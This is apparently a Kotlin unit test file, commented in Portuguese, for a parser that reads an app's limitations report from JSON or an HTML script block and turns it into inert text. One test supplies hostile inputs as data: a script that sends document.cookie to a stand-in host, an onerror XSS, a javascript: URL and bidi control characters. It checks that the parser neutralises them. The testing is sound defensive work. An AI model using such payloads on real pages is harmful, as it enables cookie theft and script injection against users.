package com.santiovox.quilproduction

import com.santiovox.quilproduction.limitations.LimitationKey
import com.santiovox.quilproduction.limitations.LimitationKinds
import com.santiovox.quilproduction.limitations.LimitationLimits
import com.santiovox.quilproduction.limitations.LimitationText
import com.santiovox.quilproduction.limitations.LimitationsParser
import com.santiovox.quilproduction.limitations.LimitationsScan
import com.santiovox.quilproduction.limitations.LimitationsScanner
import org.json.JSONArray
import org.json.JSONObject
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.File
import java.nio.file.Files

/**
 * V5 item 16: o relatório de limitações é DADO. O leitor aceita pacote e HTML, recusa o que não dá para ler com segurança,
 * e nada do que ele devolve pode virar código, permissão ou instrução.
 */
class LimitationsParserTest {
    private val temp = mutableListOf<File>()

    @After
    fun cleanUp() = temp.forEach { it.deleteRecursively() }

    private fun dir(): File = Files.createTempDirectory("quil-lim").toFile().also { temp += it }

    private fun item(id: String, feature: String = "ar.anchors", summary: String = "Âncoras somem ao girar o aparelho", extra: String = ""): String =
        """{"id":"$id","feature":"$feature","summary":${JSONObject.quote(summary)},"impact":"o app não consegue fixar objetos","evidence":"logcat: anchor lost","kind":"sdk_gap","confidence":"reported","workaround":"recriar a âncora"$extra}"""

    private fun report(vararg items: String, extra: String = ""): String =
        """{"schemaVersion":1,"appVersion":"1.2.0","targetSdkQuil":"4.7.0","items":[${items.joinToString(",")}]$extra}"""

    private fun found(text: String): com.santiovox.quilproduction.limitations.LimitationReport {
        val r = LimitationsParser.parse(text, "t")
        assertTrue(r.toString(), r is LimitationsScan.Found)
        return (r as LimitationsScan.Found).report
    }

    @Test
    fun aValidReportKeepsEveryFieldAsCleanText() {
        val r = found(report(item("a1")))
        assertEquals(1, r.items.size)
        val it = r.items[0]
        assertEquals("a1", it.id)
        assertEquals("ar.anchors", it.feature)
        assertEquals("sdk_gap", it.kind)
        assertEquals("reported", it.confidence)
        assertEquals("1.2.0", r.declaredAppVersion)
        assertEquals("4.7.0", r.targetSdkQuil)
        assertEquals(0, r.rejected)
        assertEquals(64, r.sha256.length)
    }

    @Test
    fun anEmptyListIsAValidReportAndAnAbsentFileIsNot() {
        val r = found(report())
        assertEquals(0, r.items.size)
        val d = dir()
        assertTrue(LimitationsScanner.scanBundle(d, "index.html") is LimitationsScan.Absent)
        File(d, "index.html").writeText("<html><body>sem relatório</body></html>")
        assertTrue(LimitationsScanner.scanBundle(d, "index.html") is LimitationsScan.Absent)
    }

    @Test
    fun invalidDocumentsAreRefusedWithAReasonAndNeverThrow() {
        for (bad in listOf("", "isto não é json", "[1,2]", "{\"schemaVersion\":1,\"items\":{}}", "{\"schemaVersion\":\"1\",\"items\":[]}", "{\"schemaVersion\":2,\"items\":[]}")) {
            val r = LimitationsParser.parse(bad, "t")
            assertTrue("deveria recusar: $bad -> $r", r is LimitationsScan.Invalid)
            assertTrue((r as LimitationsScan.Invalid).reason.isNotBlank())
        }
    }

    @Test
    fun itemsWithoutIdFeatureOrSummaryAreRejectedOneByOne() {
        val r = found(
            report(
                item("ok1"),
                """{"feature":"ar.anchors","summary":"sem id"}""",
                """{"id":"x","feature":"Recurso Com Espaço","summary":"feature inválida"}""",
                """{"id":"y","feature":"ar.anchors","summary":""}""",
                "42",
                item("ok2", feature = "linux.exec", summary = "A máquina virtual demora a iniciar"),
            ),
        )
        assertEquals(listOf("ok1", "ok2"), r.items.map { it.id })
        assertEquals(4, r.rejected)
    }

    @Test
    fun sameIdIdenticalCollapsesAndSameIdDifferentRejectsBoth() {
        val same = found(report(item("a"), item("a")))
        assertEquals(1, same.items.size)
        assertEquals(0, same.rejected)
        val clash = found(report(item("a"), item("a", summary = "outra coisa totalmente diferente"), item("b", feature = "linux.exec", summary = "terceiro")))
        assertEquals(listOf("b"), clash.items.map { it.id })
        assertEquals(2, clash.rejected)
        assertTrue(clash.warnings.any { it.contains("duas vezes") })
    }

    @Test
    fun theSameLimitationWithDifferentIdsCountsOnce() {
        val r = found(report(item("a"), item("b", summary = "ÂNCORAS  somem, ao girar o aparelho!")))
        assertEquals(1, r.items.size)
        assertEquals(LimitationKey.of("ar.anchors", "Âncoras somem ao girar o aparelho"), r.items[0].key)
    }

    @Test
    fun theKeyIgnoresCaseAccentsAndPunctuationButNotTheFeatureOrTheCause() {
        val base = LimitationKey.of("ar.anchors", "Âncoras somem ao girar o aparelho")
        assertEquals(base, LimitationKey.of("AR.anchors", "ancoras SOMEM ao girar o aparelho."))
        assertNotEquals(base, LimitationKey.of("ar.planes", "Âncoras somem ao girar o aparelho"))
        assertNotEquals(base, LimitationKey.of("ar.anchors", "Âncoras somem ao fechar o app"))
    }

    @Test
    fun withoutEvidenceTheClaimStaysAHypothesis() {
        val r = found(report("""{"id":"h","feature":"ar.anchors","summary":"talvez falte algo","confidence":"reproduced"}"""))
        assertEquals("hypothesis", r.items[0].confidence)
        assertTrue(r.warnings.any { it.contains("hipótese") })
        val ok = found(report(item("e", extra = ""))).items[0]
        assertEquals("reported", ok.confidence)
    }

    @Test
    fun unknownKindsAndAliasesAreNormalizedAndAppDefectsAreNotPlatformLimitations() {
        assertEquals("sdk_gap" to true, LimitationKinds.normalize("SDK"))
        assertEquals("documentation_gap" to true, LimitationKinds.normalize("doc-gap"))
        assertEquals("app_defect" to true, LimitationKinds.normalize("bug"))
        assertEquals("unknown" to false, LimitationKinds.normalize("qualquer coisa"))
        assertFalse(LimitationKinds.isPlatform("app_defect"))
        assertTrue(LimitationKinds.isPlatform("sdk_gap"))
        val r = found(report("""{"id":"k","feature":"ar.anchors","summary":"x y z","kind":"inventado","evidence":"e"}"""))
        assertEquals("unknown", r.items[0].kind)
        assertTrue(r.warnings.any { it.contains("kind não reconhecido") })
    }

    @Test
    fun maliciousTextBecomesInertTextAndNothingActiveSurvives() {
        val evil = listOf(
            "<script>fetch('https://x.test/?c='+document.cookie)</script>",
            "<img src=x onerror=alert(1)>",
            "javascript:alert(1)",
            "<iframe src=\"data:text/html,<b>oi</b>\"></iframe>",
            "texto‮oculto​\u0000\u0007 com controle",
        )
        for (e in evil) {
            val r = found(report("""{"id":"m","feature":"ar.anchors","summary":${JSONObject.quote(e)},"impact":${JSONObject.quote(e)},"evidence":${JSONObject.quote(e)},"workaround":${JSONObject.quote(e)},"requestedChange":${JSONObject.quote(e)},"kind":"sdk_gap","confidence":"reported"}"""))
            val it = r.items[0]
            for (v in listOf(it.summary, it.impact, it.evidence, it.workaround, it.requestedChange)) {
                assertFalse("sobrou marcação em: $v", v.contains('<') || v.contains('>'))
                assertTrue("sobrou controle/inversão em: $v", v.none { c -> c.isISOControl() && c != '\n' } && v.none { c -> c in "‮​‪⁦" })
            }
        }
        val marked = found(report("""{"id":"m","feature":"ar.anchors","summary":"<script>1</script>","evidence":"e"}"""))
        assertTrue(marked.warnings.any { it.contains("marcação ativa") })
        assertEquals("‹script›1‹/script›", marked.items[0].summary)
    }

    @Test
    fun secretsPastedFromLogsAreMaskedBeforeTheyAreStored() {
        val secret = "Authorization: Bearer abcdefghijklmnop123456"
        val zeroWidth = "Authorization: Bear\u200Ber abcdefghijklmnop123456"
        for (s in listOf(secret, zeroWidth)) {
            val r = found(report("""{"id":"s","feature":"ar.anchors","summary":"vi isto no log","evidence":${JSONObject.quote(s)},"impact":${JSONObject.quote("senha=minhaSenha99 e $s")}}"""))
            val it = r.items[0]
            assertFalse(it.evidence, it.evidence.contains("abcdefghijklmnop123456"))
            assertFalse(it.impact, it.impact.contains("abcdefghijklmnop123456") || it.impact.contains("minhaSenha99"))
        }
    }

    @Test
    fun theLimitsWarnInsteadOfDeleting() {
        val long = "a".repeat(500)
        val r = found(report("""{"id":"l","feature":"ar.anchors","summary":"$long","impact":"${"b".repeat(5000)}","evidence":"e"}"""))
        assertEquals(LimitationLimits.MAX_SUMMARY, r.items[0].summary.length)
        assertTrue(r.items[0].summary.endsWith("…"))
        assertTrue(r.items[0].impact.length <= LimitationLimits.MAX_DETAIL)
        assertTrue(r.warnings.any { it.contains("cortados") })

        val many = (1..150).map { item("i$it", feature = "recurso.$it", summary = "limitação número $it") }
        val m = found(report(*many.toTypedArray()))
        assertEquals(LimitationLimits.MAX_ITEMS, m.items.size)
        assertTrue(m.warnings.any { it.contains("150 itens") })

        val huge = report(item("a"), extra = ",\"nota\":\"${"x".repeat(LimitationLimits.MAX_REPORT_BYTES)}\"")
        val big = LimitationsParser.parse(huge, "t")
        assertTrue(big is LimitationsScan.Invalid)
        assertTrue((big as LimitationsScan.Invalid).reason.contains("intacto"))
    }

    @Test
    fun truncationNeverSplitsASurrogatePair() {
        val s = "x".repeat(198) + "😀😀😀"
        val c = LimitationText.clean(s, 200)
        assertTrue(c.truncated)
        assertTrue(c.text.none { Character.isSurrogate(it) && c.text.indexOf(it) == c.text.length - 2 })
        assertFalse(Character.isHighSurrogate(c.text[c.text.length - 2]))
    }

    @Test
    fun unknownFieldsAreIgnoredWithAWarning() {
        val r = found(report(item("a", extra = ",\"script\":\"eval('1')\",\"permissions\":[\"camera\"]")))
        assertEquals(1, r.items.size)
        assertTrue(r.warnings.any { it.contains("desconhecidos") })
    }

    // ------------------------------------------------------------------ HTML

    private fun html(block: String) = "<!doctype html><html><head><title>app</title>$block</head><body><script>var a=1;</script></body></html>"

    private fun block(json: String, type: String = "application/quil-limitations+json") = "<script type=\"$type\">$json</script>"

    @Test
    fun theInertBlockInsideTheHtmlIsRead() {
        val tmp = dir()
        val scan = LimitationsScanner.scanText(html(block(report(item("h1")))), File(tmp, "a.html"))
        assertTrue(scan.toString(), scan is LimitationsScan.Found)
        assertEquals("h1", (scan as LimitationsScan.Found).report.items[0].id)
        assertTrue(scan.report.source.contains("quil-limitations+json"))
    }

    @Test
    fun theEscapedLessThanOfTheContractRoundTripsAndStaysInert() {
        val tmp = dir()
        val json = report("""{"id":"e","feature":"ar.anchors","summary":"vimos <script> no log","evidence":"e"}""")
        val scan = LimitationsScanner.scanText(html(block(json)), File(tmp, "b.html")) as LimitationsScan.Found
        assertEquals("vimos ‹script› no log", scan.report.items[0].summary)
    }

    @Test
    fun aMentionOutsideAScriptTagIsNotAReport() {
        val tmp = dir()
        val page = "<html><body><p>o tipo é application/quil-limitations+json, mas não há tag</p><script>var t='application/quil-limitations+json';</script></body></html>"
        val scan = LimitationsScanner.scanText(page, File(tmp, "c.html"))
        assertTrue(scan.toString(), scan is LimitationsScan.Absent || scan is LimitationsScan.Invalid)
        // uma tag com outro tipo não conta
        assertTrue(LimitationsScanner.scanText(html(block(report(item("z")), type = "application/json")), File(tmp, "d.html")) is LimitationsScan.Absent)
    }

    @Test
    fun twoDifferentBlocksAreAmbiguousAndNobodyEnters() {
        val tmp = dir()
        val two = html(block(report(item("a"))) + block(report(item("b", summary = "outra causa"))))
        val scan = LimitationsScanner.scanText(two, File(tmp, "e.html"))
        assertTrue(scan.toString(), scan is LimitationsScan.Invalid)
        assertTrue((scan as LimitationsScan.Invalid).reason.contains("ambígua"))
        // o mesmo bloco repetido não é ambíguo
        val twin = html(block(report(item("a"))) + block(report(item("a"))))
        assertTrue(LimitationsScanner.scanText(twin, File(tmp, "f.html")) is LimitationsScan.Found)
    }

    @Test
    fun anUnterminatedOrOversizedBlockIsInvalidAndTheFileIsUntouched() {
        val tmp = dir()
        val f = File(tmp, "g.html")
        val body = "<html><script type=\"application/quil-limitations+json\">{\"schemaVersion\":1,\"items\":[]"
        f.writeText(body)
        val before = f.readBytes()
        assertTrue(LimitationsScanner.scanHtml(f) is LimitationsScan.Invalid)
        assertTrue("o original não pode mudar", before.contentEquals(f.readBytes()))
        val big = html(block(report(item("a"), extra = ",\"nota\":\"${"x".repeat(LimitationLimits.MAX_REPORT_BYTES + 10)}\"")))
        assertTrue(LimitationsScanner.scanText(big, File(tmp, "h.html")) is LimitationsScan.Invalid)
    }

    @Test
    fun aLargeHtmlIsScannedWithoutLoadingItWhole() {
        val tmp = dir()
        val f = File(tmp, "grande.html")
        f.outputStream().buffered().use { out ->
            out.write("<html><head>".toByteArray())
            val chunk = ByteArray(1024 * 1024) { 'A'.code.toByte() }
            repeat(24) { out.write(chunk) }
            out.write(block(report(item("depois-dos-24-mb"))).toByteArray())
            out.write("</head></html>".toByteArray())
        }
        val scan = LimitationsScanner.scanHtml(f)
        assertTrue(scan.toString(), scan is LimitationsScan.Found)
        assertEquals("depois-dos-24-mb", (scan as LimitationsScan.Found).report.items[0].id)
    }

    // ------------------------------------------------------------------ pacote

    @Test
    fun aBundleReadsTheRootFileAndTheEntryHtmlAndRefusesWhenTheyDisagree() {
        val d = dir()
        File(d, "quil.limitations.json").writeText(report(item("a")))
        File(d, "index.html").writeText(html(block(report(item("a")))))
        val same = LimitationsScanner.scanBundle(d, "index.html")
        assertTrue(same.toString(), same is LimitationsScan.Found)
        File(d, "index.html").writeText(html(block(report(item("a", summary = "outra causa diferente")))))
        val clash = LimitationsScanner.scanBundle(d, "index.html")
        assertTrue(clash.toString(), clash is LimitationsScan.Invalid)
        File(d, "index.html").writeText(html(""))
        assertTrue(LimitationsScanner.scanBundle(d, "index.html") is LimitationsScan.Found)
    }

    @Test
    fun aHugeRootFileIsRefusedWithoutBeingReadAndWithoutBeingChanged() {
        val d = dir()
        val f = File(d, "quil.limitations.json")
        f.writeBytes(ByteArray(LimitationLimits.MAX_REPORT_BYTES + 1024) { ' '.code.toByte() })
        val size = f.length()
        val scan = LimitationsScanner.scanBundle(d, "index.html")
        assertTrue(scan is LimitationsScan.Invalid)
        assertEquals(size, f.length())
    }

    @Test
    fun theImporterOnlyHandsOverTextFields() {
        val r = found(report(item("a")))
        val json = JSONArray().also { arr -> r.items.forEach { arr.put(JSONObject().put("summary", it.summary).put("kind", it.kind)) } }
        assertEquals(1, json.length())
        // o modelo de dados do relatório não tem campo de comando, URL, permissão ou código
        val fields = com.santiovox.quilproduction.limitations.LimitationItem::class.java.declaredFields.map { it.name }.toSet()
        assertTrue(fields.none { f -> f.lowercase().let { "permission" in it || "command" in it || "url" in it || "code" in it || "script" in it } })
    }
}
